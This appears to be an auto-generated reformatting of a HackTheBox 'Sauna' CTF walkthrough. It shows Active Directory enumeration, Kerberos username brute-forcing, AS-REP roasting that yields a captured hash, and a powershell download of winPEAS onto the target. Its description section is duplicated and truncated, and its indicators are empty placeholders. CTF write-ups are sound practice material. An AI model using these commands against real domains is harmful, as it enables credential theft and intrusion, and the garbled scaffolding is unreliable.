# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DB47C69CAE6CDCA4`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Sauna/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Sauna/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon Port scan 53/tcp domain Simple DNS Plus 80/tcp http Microsoft IIS httpd 10.0 88/tcp kerberos-sec 135/tcp RPC 389/tcp ladp Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL0., Site: Default-First-Site-Name) 445/tcp SMB 5985/tcp http Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP) Enumerate the pages and services: 80/tcp http: I did not find anything useful such as the login page or the web-console. But there is something funny:So many bank account managers but only one security manager.In this team, only one security manager, that means we can try to brute the credit. This would need the right credit. There are many information about the dns and domain service.But I did not use that in the end. 53/tcp domain In this place, fsmith would be very interesting for us. I guess this username is for him. m0chan has a great post on attacking Kerberos that includes AS-REP Roas

## Concept

1,Recon Port scan 53/tcp domain Simple DNS Plus 80/tcp http Microsoft IIS httpd 10.0 88/tcp kerberos-sec 135/tcp RPC 389/tcp ladp Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL0., Site: Default-First-Site-Name) 445/tcp SMB 5985/tcp http Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP) Enumerate the pages and services: 80/tcp http: I did not find anything useful such as the login page or the web-console. But there is something funny:So many bank account managers but only one security manager.In this team, only one security manager, that means we can try to brute the credit. This would need the right credit. There are many information about the dns and domain service.But I did not use that in the end. 53/tcp domain In this place, fsmith would be very interesting for us. I guess this username is for him. m0chan has a great post on attacking Kerberos that includes AS-REP Roas

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

wget, python, file, hashcat, smbclient, crackmapexec, impacket, bloodhound, evil-winrm, dig

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** smbmap -H {target_ip}
[+] Finding open SMB ports....
[+] User SMB session established on {target_ip}...
[+] IP: {target_ip}:445        Name: {target_ip}                                      
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
[!] Access Denied

smbclient -N -L //{target_ip}           
Anonymous login successful

        Sharename       Type      Comment
        ---------       ----      -------
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to {target_ip} failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
ldapsearch -x -H ldap://{target_ip} -s base namingcontexts

# extended LDIF
#
# LDAPv3
# base <> (default) with scope baseObject
# filter: (objectclass=*)
# requesting: namingcontexts 
#

#
dn:
namingcontexts: DC=EGOTISTICAL-BANK,DC=LOCAL
namingcontexts: CN=Configuration,DC=EGOTISTICAL-BANK,DC=LOCAL
namingcontexts: CN=Schema,CN=Configuration,DC=EGOTISTICAL-BANK,DC=LOCAL
namingcontexts: DC=DomainDnsZones,DC=EGOTISTICAL-BANK,DC=LOCAL
namingcontexts: DC=ForestDnsZones,DC=EGOTISTICAL-BANK,DC=LOCAL

# search result
search: 2
result: 0 Success

# numResponses: 2
# numEntries: 1

ldapsearch -x -H ldap://{target_ip} -b 'DC=EGOTISTICAL-BANK,DC=LOCAL'
# extended LDIF
#
# LDAPv3
# base  with scope subtree
# filter: (objectclass=*)
# requesting: ALL
#

# EGOTISTICAL-BANK.LOCAL
dn: DC=EGOTISTICAL-BANK,DC=LOCAL
objectClass: top
objectClass: domain
objectClass: domainDNS
distinguishedName: DC=EGOTISTICAL-BANK,DC=LOCAL
instanceType: 5
whenCreated: 20200123054425.0Z
whenChanged: 20240918152846.0Z
subRefs: DC=ForestDnsZones,DC=EGOTISTICAL-BANK,DC=LOCAL
subRefs: DC=DomainDnsZones,DC=EGOTISTICAL-BANK,DC=LOCAL
subRefs: CN=Configuration,DC=EGOTISTICAL-BANK,DC=LOCAL
uSNCr

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
dig axfr @{target_ip} sauna.htb

; > DiG 9.20.1-1-Debian > axfr @{target_ip} sauna.htb
; (1 server found)
;; global options: +cmd
; Transfer failed.

dig axfr @{target_ip} egotistical-bank.htb

; > DiG 9.20.1-1-Debian > axfr @{target_ip} egotistical-bank.htb
; (1 server found)
;; global options: +cmd
; Transfer failed.
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
kerbrute userenum -d EGOTISTICAL-BANK.LOCAL /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt --dc {target_ip}

We can use kerbrute, but don't have arm64 version, so I would use crackmapexec to replace it.

crackmapexec smb {target_ip} -u /usr/share/wordlists/Seclists/Usernames/xato-net-10-million-usernames.txt -p '' --kerberos -d EGOTISTICAL-BANK.LOCAL

2020/02/15 14:41:59 >  [+] VALID USERNAME:       administrator@EGOTISTICAL-BANK.LOCAL
2020/02/15 14:42:46 >  [+] VALID USERNAME:       hsmith@EGOTISTICAL-BANK.LOCAL
2020/02/15 14:42:54 >  [+] VALID USERNAME:       Administrator@EGOTISTICAL-BANK.LOCAL
2020/02/15 14:43:21 >  [+] VALID USERNAME:       fsmith@EGOTISTICAL-BANK.LOCAL
2020/02/15 14:47:43 >  [+] VALID USERNAME:       Fsmith@EGOTISTICAL-BANK.LOCAL
2020/02/15 16:01:56 >  [+] VALID USERNAME:       sauna@EGOTISTICAL-BANK.LOCAL
2020/02/16 03:13:54 >  [+] VALID USERNAME:       FSmith@EGOTISTICAL-BANK.LOCAL
2020/02/16 03:13:54 >  [+] VALID USERNAME:       FSMITH@EGOTISTICAL-BANK.LOCAL

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
/opt/utilities/impacket/examples/GetNPUsers.py 'EGOTISTICAL-BANK.LOCAL/' -usersfile user.txt -format hashcat -outputfile hashes.aspreroast -dc-ip {target_ip}

GetNPUsers.py 'EGOTISTICAL-BANK.LOCAL/' -usersfile users.txt -format hashcat -outputfile hashes.aspreroast -dc-ip {target_ip}
Impacket v0.9.21-dev - Copyright 2019 SecureAuth Corporation

[-] User administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User hsmith doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User sauna doesn't have UF_DONT_REQUIRE_PREAUTH set

cat hashes.aspreroast
$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL:a89b6e78741dfb23312bc04c1892e558$a9aff5e5a5080949e6e4f4bbd690230277b586e7717b3328a80b636872f77b9deb765e5e6fab3c51b4414452bc4d4ad4a1705b2c5c42ea584bfe170fa8f54a89a095c3829e489609d74fd10a124dbf8445a1de2ed213f4682a679ab654d0344ff869b959c79677790e99268944acd41c628e70491487ffb6bcef332b74706ccecf70f64af110897b852d3a8e7b3e55c740c879669481115685915ec251e0316b682a5ca1c77b5294efae72d3642117d84429269f5eaea23c3b01b6beaf59c63ffaf5994e180e467de8675928929b754db7fc8c7e773da473649af149def29e5ffb5f94b5cb7912b68ccbee741b6e205ce8388d973b9b59cf7c8606de4bb149c0
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** upload it:
powershell wget http://{target_ip}/winPEASx64.exe -outfile winPEASx64.exe

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Sauna/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Sauna/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
